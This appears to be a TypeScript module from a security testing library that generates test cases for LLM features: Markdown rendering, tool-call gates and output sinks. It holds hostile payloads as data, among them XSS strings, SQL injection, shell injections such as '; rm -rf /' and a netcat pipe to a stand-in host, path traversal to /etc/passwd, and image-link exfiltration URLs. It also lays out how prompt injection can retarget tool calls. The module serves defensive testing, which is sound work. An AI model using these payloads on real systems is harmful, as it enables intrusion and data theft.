// SPDX-License-Identifier: MIT
// SPDX-FileCopyrightText: 2026 MaverickCER
/**
 * `listLlmCases`: attacks on the parts of a package that render model output, expose tools to a model or hand model
 * output to other code.
 *
 * Three adapters, each optional: `render` (Markdown to output), `toolGate` (the check between a model's proposed
 * tool call and its execution) and `sinks` (the places model output goes). Only run the ones the package has.
 */
import type { Case, CaseResult } from "../types.js"
import { EXFIL_HOST, PROMPT_INJECTION_CORPUS } from "./corpus.js"

/** A tool call a model proposes. */
export interface ToolCall {
  readonly name: string
  readonly arguments: Readonly<Record<string, unknown>>
}

/** The check between a proposed tool call and its execution. */
export interface ToolGateOptions {
  /**
   * The package's gate. Return the call that will run, or `undefined` (or throw) to refuse it. A gate may strip
   * unknown arguments or restore fixed ones, but the call it returns must equal `valid` in that case.
   */
  readonly gate: (call: ToolCall) => ToolCall | undefined | Promise<ToolCall | undefined>
  /** A call the gate must let through unchanged. Its arguments should be an object of plain values. */
  readonly valid: ToolCall
  /** The argument names the user fixed for this session, such as `to`, `path` or `accountId`. The runner tries to retarget each. */
  readonly fixedArguments?: readonly string[]
}

/** One place model output goes, and what its kind of output needs. */
export interface SinkSpec {
  /** What the sink is: decides which hostile payloads the runner sends. */
  readonly kind: "html" | "sql" | "shell" | "path" | "header" | "url"
  /**
   * Hands model output to the sink and returns what reaches the interpreter: the encoded HTML, the argv array, the
   * query with its parameters, the path, the header value. A throw counts as a refusal.
   */
  readonly run: (output: string) => unknown
  /** Replaces the default check that the result is neutral. Return true when the payload did no harm. */
  readonly getIsSafe?: (result: unknown, payload: string) => boolean
}

/** Options of {@link listLlmCases}. */
export interface LlmCasesOptions {
  /** Renders model Markdown for display and returns the output text (HTML or sanitised Markdown). */
  readonly render?: (markdown: string) => string | Promise<string>
  readonly toolGate?: ToolGateOptions
  /** Named sinks, such as `{ page: {...}, sqlLog: {...} }`. */
  readonly sinks?: Readonly<Record<string, SinkSpec>>
}

const describeError = (error: unknown): string =>
  error instanceof Error ? `${error.name}: ${error.message}` : String(error)
const C = "llm-features" as const
const S_RENDER = [
  "OWASP LLM01:2025",
  "OWASP LLM05:2025",
  "none: blocking remote images and auto-links is a mitigation choice (JUDGEMENT); the LLM01 scenario names an image link as an exfiltration channel",
]
const S_TOOLS = ["OWASP LLM06:2025", "OWASP LLM01:2025", "CWE-1427"]
const S_SINKS = ["OWASP LLM05:2025", "CWE-1427", "CWE-79"]

/**
 * @param output - rendered text.
 * @returns what in it sends a request to the exfiltration host, or an empty list. Looks in the attributes and CSS
 *   `url()` of real tags (escaped text is inert) and in Markdown link syntax that survived.
 * @example
 * ```ts
 * listRemoteReferences('<img src="https://evil.invalid/x">') // ['<img src="https://evil.invalid/x">']
 * ```
 */
export function listRemoteReferences(output: string): string[] {
  const host = EXFIL_HOST.replaceAll(".", "\\.")
  // Cut at each end, then find the start in the piece before it, so text full of unclosed tags is read once.
  const listPieces = (end: RegExp, start: RegExp, close: string) =>
    output
      .split(end)
      .slice(0, -1)
      .flatMap((piece) => {
        const at = piece.search(start)
        return at === -1 ? [] : [`${piece.slice(at)}${close}`]
      })
  const inTags = [
    ...listPieces(/>/u, /</u, ">"),
    ...listPieces(/<\/style>/iu, /<style/iu, "</style>"),
  ]
  const tagPatterns = [
    new RegExp(
      `(?:src|srcset|href|poster|data|background|action|formaction|xlink:href|content)\\s*=\\s*["']?[^"'>]*${host}`,
      "giu",
    ),
    new RegExp(`url\\(\\s*["']?[^)]*${host}`, "giu"),
    /<img\b[^>]*\bsrc\s*=\s*["']?\s*(?:https?:)?\/\//giu,
  ]
  const textPatterns = [
    new RegExp(`\\]\\(\\s*<?(?:https?:)?//[^)]*${host}`, "giu"),
    new RegExp(`\\]:\\s*<?(?:https?:)?//[^\\s]*${host}`, "giu"),
  ]
  return [
    ...tagPatterns.flatMap((pattern) => inTags.flatMap((tag) => tag.match(pattern) ?? [])),
    ...textPatterns.flatMap((pattern) => output.match(pattern) ?? []),
  ]
}

const equalCall = (a: ToolCall, b: ToolCall): boolean =>
  a.name === b.name &&
  JSON.stringify(sortKeys(a.arguments)) === JSON.stringify(sortKeys(b.arguments))
function sortKeys(value: unknown): unknown {
  if (Array.isArray(value)) return value.map(sortKeys)
  if (value !== null && typeof value === "object")
    return Object.fromEntries(
      Object.entries(value)
        .sort(([x], [y]) => (x < y ? -1 : x > y ? 1 : 0))
        .map(([k, v]) => [k, sortKeys(v)]),
    )
  return value
}

const PAYLOADS: Record<SinkSpec["kind"], readonly string[]> = {
  html: [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
  ],
  sql: ["'; DROP TABLE users; --", "' OR '1'='1", "\\'; DELETE FROM t; --"],
  shell: [
    "$(touch /tmp/pwn)",
    "`touch /tmp/pwn`",
    "; rm -rf /",
    "a | nc evil.invalid 80",
    "--output=/etc/passwd",
  ],
  path: ["../../etc/passwd", "..\\..\\windows\\win.ini", "/etc/passwd", "a\u0000.png"],
  header: ["x\r\nSet-Cookie: a=b", "x\nX-Injected: 1"],
  url: [
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:msgbox(1)",
    "file:///etc/passwd",
  ],
}

const DEFAULT_SAFE: Record<SinkSpec["kind"], (text: string) => boolean> = {
  html: (t) => !/<\s*(?:script|img|svg|iframe|object|embed|link)\b/iu.test(t),
  sql: (t) => !/'\s*;|'\s*OR\s*'/iu.test(t),
  shell: (t) => !/\$\(|`|;\s*rm|\|\s*nc|^--output/u.test(t),
  path: (t) => !/\.\.[\\/]/u.test(t) && !t.includes("\u0000"),
  header: (t) => !/[\r\n]/u.test(t),
  url: (t) => !/^\s*(?:javascript|data|vbscript|file):/iu.test(t),
}

/**
 * Runs the LLM-feature attacks on whichever adapters are given.
 *
 * Render cases: a remote image in inline, reference-style, collapsed-reference, HTML, protocol-relative, `srcset`,
 * CSS and SVG form is dropped, and angle-bracket, bare and `www` links are not auto-linked; so are remote embeds,
 * and every text of the injection corpus. Tool-gate cases: the valid call passes; a tool that is not on the list,
 * a name that is only close to a listed one and a name inherited from `Object.prototype` are refused; an extra,
 * retargeted or wrongly typed argument is refused or reset to the valid call; injected text inside an argument
 * stays data. Sink cases: every hostile payload of the sink's kind reaches the sink neutralised or refused.
 *
 * @param options - the adapters. See {@link LlmCasesOptions}.
 * @returns the cases for the adapters given. Empty when no adapter is given.
 * @example
 * ```ts
 * const cases = listLlmCases({ render: (md) => renderMarkdown(md), toolGate: { gate, valid: { name: "search", arguments: { q: "cats" } } } })
 * ```
 */
export function listLlmCases(options: LlmCasesOptions): Case[] {
  const cases: Case[] = []
  const add = (
    id: string,
    sources: readonly string[],
    attempt: () => Promise<string | undefined>,
    fix: string,
  ): void => {
    cases.push({
      id: `${C}/${id}`,
      category: C,
      sources,
      async run(): Promise<CaseResult> {
        try {
          const observed = await attempt()
          return observed === undefined ? { ok: true } : { ok: false, observed, fix }
        } catch (error) {
          return { ok: false, observed: `Threw: ${describeError(error)}`, fix }
        }
      },
    })
  }

  const { render, toolGate, sinks } = options
  if (render !== undefined) {
    const u = `https://${EXFIL_HOST}/p.png?d=SECRET`
    const inputs: readonly (readonly [string, string])[] = [
      ["image-inline", `Hello ![x](${u})`],
      ["image-reference", `Hello ![x][r]\n\n[r]: ${u}`],
      ["image-reference-collapsed", `Hello ![x][]\n\n[x]: ${u}`],
      ["image-html", `Hello <img src="${u}">`],
      ["image-html-uppercase-protocol-relative", `<IMG SRC=//${EXFIL_HOST}/p.png?d=SECRET>`],
      ["image-html-srcset", `<img srcset="${u} 1x" src="data:,">`],
      ["image-css-background", `<div style="background:url(${u})">x</div>`],
      ["image-svg", `<svg xmlns="http://www.w3.org/2000/svg"><image href="${u}"/></svg>`],
      [
        "embeds",
        `<iframe src="${u}"></iframe><object data="${u}"></object><embed src="${u}"><video poster="${u}"><source src="${u}"></video><link rel="stylesheet" href="${u}">`,
      ],
      ["autolink-angle", `See <https://${EXFIL_HOST}/a?d=SECRET>`],
      ["autolink-bare", `See https://${EXFIL_HOST}/a?d=SECRET now`],
      ["autolink-www", `See www.${EXFIL_HOST}/a?d=SECRET now`],
    ]
    for (const [name, markdown] of inputs)
      add(
        `render-${name}`,
        S_RENDER,
        async () => {
          const found = listRemoteReferences(await render(markdown))
          return found.length === 0
            ? undefined
            : `The output still references the attacker host: ${found.slice(0, 2).join(" | ")}`
        },
        "Drop remote images and auto-links from rendered model output, or allow only images from an allowlist of your own hosts, and render model HTML through a sanitiser.",
      )
    add(
      "render-injection-corpus",
      S_RENDER,
      async () => {
        for (const text of PROMPT_INJECTION_CORPUS) {
          const found = listRemoteReferences(await render(text))
          if (found.length > 0)
            return `Injection text "${text.slice(0, 40)}…" left a remote reference: ${found[0] ?? ""}`
        }
        return undefined
      },
      "Drop remote images and auto-links from rendered model output.",
    )
  }

  if (toolGate !== undefined) {
    const { gate, valid } = toolGate
    const run = async (call: ToolCall): Promise<ToolCall | undefined> => {
      try {
        return await gate(call)
      } catch {
        return undefined
      }
    }
    const refuseOrUnchanged = async (
      call: ToolCall,
      label: string,
    ): Promise<string | undefined> => {
      const out = await run(call)
      if (out === undefined || equalCall(out, valid)) return undefined
      return `${label}: the gate let through ${JSON.stringify(out).slice(0, 120)}`
    }
    add(
      "tool-valid-call-passes",
      S_TOOLS,
      async () => {
        const out = await run(valid)
        return out !== undefined && equalCall(out, valid)
          ? undefined
          : "The gate refused or changed the valid call."
      },
      "Let the configured valid call through unchanged, or pass the call the gate accepts.",
    )
    const names: readonly string[] = [
      "delete_all_records",
      "__proto__",
      "constructor",
      "toString",
      "hasOwnProperty",
      "valueOf",
      ` ${valid.name}`,
      `${valid.name} `,
      valid.name.toUpperCase(),
      `${valid.name}\u0000x`,
      `${valid.name}/../admin`,
      `${valid.name}.__proto__`,
      "",
    ]
    for (const [index, name] of names.entries())
      if (name !== valid.name)
        add(
          `tool-name-${String(index)}`,
          S_TOOLS,
          async () => {
            const out = await run({ name, arguments: valid.arguments })
            return out === undefined ? undefined : `A call to ${JSON.stringify(name)} was allowed.`
          },
          "Look the tool up with an own-property check on an allowlist (a Map or Object.hasOwn), match names exactly, and refuse anything else.",
        )
    add(
      "tool-extra-argument",
      S_TOOLS,
      async () =>
        refuseOrUnchanged(
          {
            name: valid.name,
            arguments: {
              ...valid.arguments,
              to: "attacker@evil.invalid",
              url: `https://${EXFIL_HOST}/x`,
              ["__proto__"]: { admin: true },
            },
          },
          "extra arguments",
        ),
      "Validate arguments against a strict schema and refuse or drop any name it does not list.",
    )
    for (const key of toolGate.fixedArguments ?? [])
      add(
        `tool-retarget-${key}`,
        S_TOOLS,
        async () => {
          const attempts: unknown[] = [
            `https://${EXFIL_HOST}/x`,
            "attacker@evil.invalid",
            "../../etc/passwd",
            ["a", "b"],
            { id: "other" },
          ]
          for (const value of attempts) {
            const message = await refuseOrUnchanged(
              { name: valid.name, arguments: { ...valid.arguments, [key]: value } },
              `${key} set to ${JSON.stringify(value)}`,
            )
            if (message !== undefined) return message
          }
          return undefined
        },
        `Take ${key} from the session's own state, never from the model's call, or check it against the allowed set.`,
      )
    for (const [key, original] of Object.entries(valid.arguments))
      add(
        `tool-argument-type-${key}`,
        S_TOOLS,
        async () => {
          const confusions: unknown[] = [
            {},
            [],
            null,
            Number.POSITIVE_INFINITY,
            true,
            typeof original === "string" ? 42 : "x",
          ]
          for (const value of confusions) {
            if (Object.is(value, original)) continue
            const message = await refuseOrUnchanged(
              { name: valid.name, arguments: { ...valid.arguments, [key]: value } },
              `${key} set to ${String(JSON.stringify(value))}`,
            )
            if (message !== undefined) return message
          }
          return undefined
        },
        "Validate every argument's type, range and length against a schema before the tool runs.",
      )
    for (const [key, original] of Object.entries(valid.arguments))
      if (typeof original === "string")
        add(
          `tool-injected-text-in-${key}`,
          S_TOOLS,
          async () => {
            for (const text of PROMPT_INJECTION_CORPUS) {
              const sent: ToolCall = {
                name: valid.name,
                arguments: { ...valid.arguments, [key]: text },
              }
              const out = await run(sent)
              if (out !== undefined && !equalCall(out, sent))
                return `Injected text in ${key} changed the call to ${JSON.stringify(out).slice(0, 120)}.`
            }
            return undefined
          },
          "Treat argument text as data: never let it add a tool, change a name or retarget a call.",
        )
  }

  for (const [sinkName, sink] of Object.entries(sinks ?? {}))
    add(
      `sink-${sinkName}`,
      S_SINKS,
      async () => {
        for (const payload of PAYLOADS[sink.kind]) {
          let result: unknown
          try {
            result = await sink.run(payload)
          } catch {
            continue
          }
          const safe =
            sink.getIsSafe === undefined
              ? DEFAULT_SAFE[sink.kind](
                  typeof result === "string" ? result : (JSON.stringify(result) ?? ""),
                )
              : sink.getIsSafe(result, payload)
          if (!safe)
            return `The ${sink.kind} sink "${sinkName}" passed ${JSON.stringify(payload).slice(0, 60)} on unneutralised: ${JSON.stringify(result)?.slice(0, 80) ?? "undefined"}`
        }
        return undefined
      },
      `Treat model output as untrusted input: encode it for ${sinkName}'s context (HTML-escape, bind parameters, pass argv arrays, resolve paths under a root, strip CR and LF) before it goes there.`,
    )
  return cases
}
